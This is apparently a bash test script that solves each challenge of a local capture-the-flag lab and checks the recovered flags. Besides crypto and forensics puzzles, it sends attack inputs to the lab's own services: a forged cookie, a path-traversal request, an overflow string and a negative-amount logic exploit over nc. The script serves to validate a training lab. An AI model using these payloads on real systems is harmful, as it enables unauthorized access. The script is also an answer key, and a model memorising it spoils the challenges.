#!/bin/bash
# Solves every CTF challenge as the ctf user with the intended method and checks
# the recovered flag against the seed-derived flag.
# usage: docker exec -i breach-box bash -s < test/ctf-solve.sh
pass=0; fail=0
want() { python3 -c "import sys;sys.path.insert(0,'/opt/nova');from ctflib import flag;print(flag('$1'))"; }
as() { runuser -u ctf -- bash -c "cd /home/ctf && $1" 2>/dev/null </dev/null; }
check() {
  local w; w=$(want "$1")
  if [ "$2" = "$w" ]; then pass=$((pass+1)); printf '  ok   %-14s\n' "$1"
  else fail=$((fail+1)); printf '  FAIL %-14s want[%s] got[%s]\n' "$1" "$w" "$2"; fi
}

check crypto-xor "$(as "python3 -c \"
d=bytes.fromhex(open('crypto/xor_cipher.hex').read().strip())
for k in range(256):
  t=bytes(b^k for b in d)
  if t.startswith(b'BREACH{'): print(t.decode()); break\"")"

check crypto-rxor "$(as "python3 -c \"
import base64
ct=base64.b64decode(open('crypto/stream.b64').read().strip())
crib=b'BREACH{'
key=bytes(ct[i]^crib[i] for i in range(5))
print(bytes(ct[i]^key[i%5] for i in range(len(ct))).decode())\"")"

check crypto-rsa "$(as "python3 -c \"
import re
s=open('crypto/rsa.txt').read()
c=int(re.search('c = (\d+)',s).group(1))
lo,hi=0,1<<400
while lo<hi:
  m=(lo+hi)//2
  if m**3<c: lo=m+1
  else: hi=m
print(lo.to_bytes((lo.bit_length()+7)//8,'big').decode())\"")"

check for-zip "$(as "unzip -z forensics/manifest.zip 2>/dev/null | grep -o 'BREACH{[^}]*}'")"

check for-carve "$(as "o=\$(grep -aboP '\x50\x4b\x03\x04' forensics/sensor.dat | head -1 | cut -d: -f1); d=\$(mktemp -d); dd if=forensics/sensor.dat of=\$d/x.zip bs=1 skip=\$o 2>/dev/null; unzip -p \$d/x.zip 2>/dev/null | grep -o 'BREACH{[^}]*}'")"

check for-stego "$(as "python3 -c \"
d=open('forensics/capture.ppm','rb').read()
i=d.index(b'255')+4 if d[:2]==b'P6' else 0
# skip header: P6\n W H\n 255\n
hdr=d.split(b'\n',3); px=hdr[3]
bits=''.join(str(b&1) for b in px)
out=bytearray()
for j in range(0,len(bits),8):
  c=int(bits[j:j+8],2)
  if c==0: break
  out.append(c)
print(out.decode())\"")"

check web-source "$(as "curl -s http://localhost:8080/ | grep -o 'BREACH{[^}]*}'")"
check web-cookie "$(as "curl -s -b 'access=granted' http://localhost:8080/vault | grep -o 'BREACH{[^}]*}'")"
check web-traversal "$(as "curl -s 'http://localhost:8080/read?doc=../staff_flag' | grep -o 'BREACH{[^}]*}'")"

check rev-pass "$(as "code=\$(strings reversing/rev-keycheck | grep -oE 'svc-[0-9]{4}' | head -1); ./reversing/rev-keycheck \$code")"

check rev-xor "$(as "python3 -c \"
import subprocess,re
o=subprocess.check_output(['objdump','-s','-j','.flagchk','reversing/rev-crackme']).decode()
hx=''.join(re.findall(r' ([0-9a-f]{2,8}) ',o)[1:])  # drop the leading addresses crudely
import subprocess as sp
# cleaner: parse the hex columns
by=bytearray()
for line in o.splitlines():
  m=re.match(r'\s+[0-9a-f]+ ((?:[0-9a-f]{2,8} ?){1,4})',line)
  if m:
    for grp in m.group(1).split():
      by+=bytes.fromhex(grp)
print(bytes(b^0x3c for b in by).decode())\"")"

check pwn-overflow "$(as "printf 'A%.0s' \$(seq 1 48) | ./pwn/pwn-console | grep -o 'BREACH{[^}]*}'")"

check pwn-logic "$(as "printf 'WITHDRAW -2000\nBUY\nQUIT\n' | nc -q1 localhost 9001 | grep -o 'BREACH{[^}]*}'")"

check misc-encode "$(as "base64 -d misc/message.txt | base32 -d | tr 'A-Za-z' 'N-ZA-Mn-za-m' | grep -o 'BREACH{[^}]*}'")"

check misc-jq "$(as "jq -r '.users[] | select(.role==\"root\" and .active==true and .token!=null) | .token' misc/users.json | grep '^BREACH{'")"

check crypto-affine "$(as "python3 -c \"
import math
ct=open('crypto/affine.txt').read().strip()
inv=lambda a:[x for x in range(26) if a*x%26==1][0]
for a in [x for x in range(1,26) if math.gcd(x,26)==1]:
  ai=inv(a)
  for b in range(26):
    def d(c):
      if 'a'<=c<='z': return chr(ai*((ord(c)-97)-b)%26+97)
      if 'A'<=c<='Z': return chr(ai*((ord(c)-65)-b)%26+65)
      return c
    t=''.join(d(c) for c in ct)
    if t.startswith('BREACH{'): print(t); raise SystemExit\"")"

check for-hexrev "$(as "xxd -r forensics/dump.hex | grep -o 'BREACH{[^}]*}'")"

check rev-gate "$(as "python3 -c \"
import subprocess,re,struct
o=subprocess.check_output(['objdump','-s','-j','.mathval','reversing/rev-gate']).decode()
by=bytearray()
for line in o.splitlines():
  m=re.match(r'\s+[0-9a-f]+ ((?:[0-9a-f]{2,8} ?){1,4})',line)
  if m:
    for g in m.group(1).split(): by+=bytes.fromhex(g)
M=int.from_bytes(by[:8],'little'); code=(M-7919)//1337
print(code)\" | ./reversing/rev-gate | grep -o 'BREACH{[^}]*}'")"

check misc-bf "$(as "python3 -c \"
c=0;o=''
for ch in open('misc/program.bf').read():
  if ch=='+': c=(c+1)%256
  elif ch=='-': c=(c-1)%256
  elif ch=='.': o+=chr(c)
print(o)\" | grep -o 'BREACH{[^}]*}'")"

echo "ctf: passed $pass, failed $fail"
[ $fail = 0 ]
